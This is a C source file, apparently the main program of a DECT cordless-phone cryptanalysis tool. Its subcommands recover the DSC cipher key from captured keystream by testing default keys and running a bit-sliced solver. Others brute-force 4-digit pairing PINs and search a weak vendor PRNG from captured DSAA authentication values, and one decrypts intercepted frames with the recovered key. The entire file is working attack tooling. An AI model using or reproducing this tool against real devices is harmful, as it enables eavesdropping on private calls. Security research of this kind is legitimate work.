#include "dsc_cipher.h"
#include "dsc_collector.h"
#include "dsc_solver.h"
#include "dsaa_attack.h"
#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static void print_usage(const char *prog) {
    printf("Usage:\n"
           "  %s solve <ks.bin>\n"
           "      Auto-checks default/test keys first, then runs bit-sliced clock-guessing.\n"
           "  %s check-defaults <ks.bin> [wordlist.txt]\n"
           "      Tests built-in default/test keys (and optional 16-hex CK lines in wordlist.txt).\n"
           "  %s pin-sweep <rs_pair_16hex> <rs_auth_16hex> <rand_f_16hex> <res1_8hex>\n"
           "      Brute-forces 4-digit pairing PINs (0000..9999) via DSAA A21->A11->A12.\n"
           "  %s prng-sweep <pin_or_ac> <rs_auth_16hex> <rand_f_16hex> <res1_8hex>\n"
           "      Pre-checks RAND_F/RS against vendor_A_PRNG and searches 2^24 pairing RS values.\n"
           "  %s decrypt <frames.bin> <16-hex-ck> <out_plain.bin>\n",
           prog, prog, prog, prog, prog);
}

static bool parse_hex_bytes(const char *hex, uint8_t *out, size_t expected_bytes) {
    if (!hex) return false;
    size_t nibbles = 0;
    uint8_t cur = 0;
    for (const char *p = hex; *p; p++) {
        char c = *p;
        if (c == ':' || c == '-' || c == ' ' || c == '\t' || c == '\r' || c == '\n')
            continue;
        int v = -1;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = 10 + (c - 'a');
        else if (c >= 'A' && c <= 'F') v = 10 + (c - 'A');
        else return false;

        if (nibbles >= expected_bytes * 2u) return false;
        if ((nibbles & 1u) == 0u) {
            cur = (uint8_t)(v << 4);
        } else {
            out[nibbles / 2u] = (uint8_t)(cur | (uint8_t)v);
        }
        nibbles++;
    }
    return nibbles == expected_bytes * 2u;
}

static void print_hex64(const uint8_t ck[DSC_KEY_BYTES]) {
    for (int i = 0; i < DSC_KEY_BYTES; i++) printf("%02X", ck[i]);
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        print_usage(argv[0]);
        return 1;
    }

    if (strcmp(argv[1], "solve") == 0 && argc >= 3) {
        dsc_ks_sample_t *samples = NULL;
        size_t count = dsc_solver_load_samples(argv[2], &samples);
        if (count == 0 || !samples) {
            fprintf(stderr, "Failed to load keystream samples from %s\n", argv[2]);
            return 1;
        }
        printf("Loaded %zu keystream samples. Checking default keys + bit-sliced solver...\n", count);

        uint8_t ck[DSC_KEY_BYTES];
        const char *preset_name = NULL;
        if (dsc_solver_try_default_keys(samples, count, ck, &preset_name)) {
            printf("DEFAULT KEY MATCHED (%s) CK: ", preset_name ? preset_name : "preset");
            print_hex64(ck);
            printf("\n");
            free(samples);
            return 0;
        }

        if (dsc_solver_recover_key(samples, count, ck)) {
            printf("KEY FOUND (CK): ");
            print_hex64(ck);
            printf("\n");
            free(samples);
            return 0;
        } else {
            printf("Key not found with current samples (%zu).\n", count);
            free(samples);
            return 2;
        }
    }

    if (strcmp(argv[1], "check-defaults") == 0 && argc >= 3) {
        dsc_ks_sample_t *samples = NULL;
        size_t count = dsc_solver_load_samples(argv[2], &samples);
        if (count == 0 || !samples) {
            fprintf(stderr, "Failed to load keystream samples from %s\n", argv[2]);
            return 1;
        }

        uint8_t ck[DSC_KEY_BYTES];
        const char *preset_name = NULL;
        if (dsc_solver_try_default_keys(samples, count, ck, &preset_name)) {
            printf("DEFAULT KEY MATCHED (%s) CK: ", preset_name ? preset_name : "preset");
            print_hex64(ck);
            printf("\n");
            free(samples);
            return 0;
        }

        if (argc >= 4) {
            FILE *wl = fopen(argv[3], "r");
            if (!wl) {
                fprintf(stderr, "Failed to open wordlist: %s\n", argv[3]);
                free(samples);
                return 1;
            }
            char line[256];
            size_t tested = 0;
            while (fgets(line, sizeof(line), wl)) {
                if (line[0] == '#' || line[0] == '\n' || line[0] == '\r') continue;
                if (parse_hex_bytes(line, ck, DSC_KEY_BYTES)) {
                    tested++;
                    if (dsc_solver_verify_key(ck, samples, count)) {
                        printf("WORDLIST KEY MATCHED (entry %zu) CK: ", tested);
                        print_hex64(ck);
                        printf("\n");
                        fclose(wl);
                        free(samples);
                        return 0;
                    }
                }
            }
            fclose(wl);
            printf("Tested %zu wordlist entries — no match.\n", tested);
        } else {
            printf("No built-in default/test key matched.\n");
        }

        free(samples);
        return 2;
    }

    if (strcmp(argv[1], "pin-sweep") == 0 && argc >= 6) {
        uint8_t rs_pair[8];
        dsaa_auth_capture_t auth;
        if (!parse_hex_bytes(argv[2], rs_pair, 8) ||
            !parse_hex_bytes(argv[3], auth.rs, 8) ||
            !parse_hex_bytes(argv[4], auth.rand_f, 8) ||
            !parse_hex_bytes(argv[5], auth.res1, 4)) {
            fprintf(stderr, "Invalid hex arguments for pin-sweep.\n");
            return 1;
        }

        char pin[5] = {0};
        uint8_t ck[DSC_KEY_BYTES] = {0};
        printf("Sweeping 4-digit PINs (0000..9999)...\n");
        if (dsaa_search_4digit_pin(rs_pair, &auth, pin, ck)) {
            printf("PIN FOUND: %s  CK: ", pin);
            print_hex64(ck);
            printf("\n");
            return 0;
        }
        printf("No 4-digit PIN matched.\n");
        return 2;
    }

    if (strcmp(argv[1], "prng-sweep") == 0 && argc >= 6) {
        const char *pin_str = argv[2];
        dsaa_auth_capture_t auth;
        if (!pin_str || strlen(pin_str) == 0 ||
            !parse_hex_bytes(argv[3], auth.rs, 8) ||
            !parse_hex_bytes(argv[4], auth.rand_f, 8) ||
            !parse_hex_bytes(argv[5], auth.res1, 4)) {
            fprintf(stderr, "Invalid arguments for prng-sweep.\n");
            return 1;
        }

        uint8_t xv = 0;
        uint16_t cnt = 0;
        bool randf_weak = dsaa_is_vendor_a_prng_output(auth.rand_f, &xv, &cnt);
        bool rs_weak    = dsaa_is_vendor_a_prng_output(auth.rs, &xv, &cnt);
        if (randf_weak || rs_weak) {
            printf("[PRE-CHECK] Weak vendor_A_PRNG detected! (xorval=0x%02X, counter=0x%04X)\n", xv, cnt);
        } else {
            printf("[PRE-CHECK] Warning: neither RAND_F nor RS_AUTH matches vendor_A_PRNG pattern; searching anyway...\n");
        }

        uint8_t ck[DSC_KEY_BYTES] = {0};
        printf("Searching vendor_A_PRNG (2^24 candidates) for PIN/AC \"%s\"...\n", pin_str);
        if (dsaa_search_vendor_a_prng((const uint8_t *)pin_str, strlen(pin_str), &auth, ck, &xv, &cnt)) {
            printf("MATCH FOUND! RS_pairing xorval=0x%02X counter=0x%04X  CK: ", xv, cnt);
            print_hex64(ck);
            printf("\n");
            return 0;
        }
        printf("No vendor_A_PRNG match for PIN/AC \"%s\".\n", pin_str);
        return 2;
    }

    if (strcmp(argv[1], "decrypt") == 0 && argc >= 5) {
        uint8_t ck[DSC_KEY_BYTES];
        if (!parse_hex_bytes(argv[3], ck, DSC_KEY_BYTES)) {
            fprintf(stderr, "Invalid 16-hex CK: %s\n", argv[3]);
            return 1;
        }
        FILE *fin  = fopen(argv[2], "rb");
        FILE *fout = fopen(argv[4], "wb");
        if (!fin || !fout) {
            fprintf(stderr, "Failed to open input/output files.\n");
            if (fin) fclose(fin);
            if (fout) fclose(fout);
            return 1;
        }

        dsc_frame_record_t rec;
        uint8_t ks[DSC_KEYSTREAM_BYTES];
        uint8_t plain_b[DSC_BFIELD_BYTES];
        size_t frames = 0;
        while (fread(&rec, sizeof(rec), 1, fin) == 1) {
            dsc_keystream(ck, rec.iv, ks);
            dsc_decrypt_bfield_unprotected(ks, (dsc_direction_t)rec.dir, rec.b_cipher, plain_b);
            fwrite(plain_b, DSC_BFIELD_BYTES, 1, fout);
            frames++;
        }
        fclose(fin);
        fclose(fout);
        printf("Decrypted %zu frames to %s\n", frames, argv[4]);
        return 0;
    }

    print_usage(argv[0]);
    return 1;
}
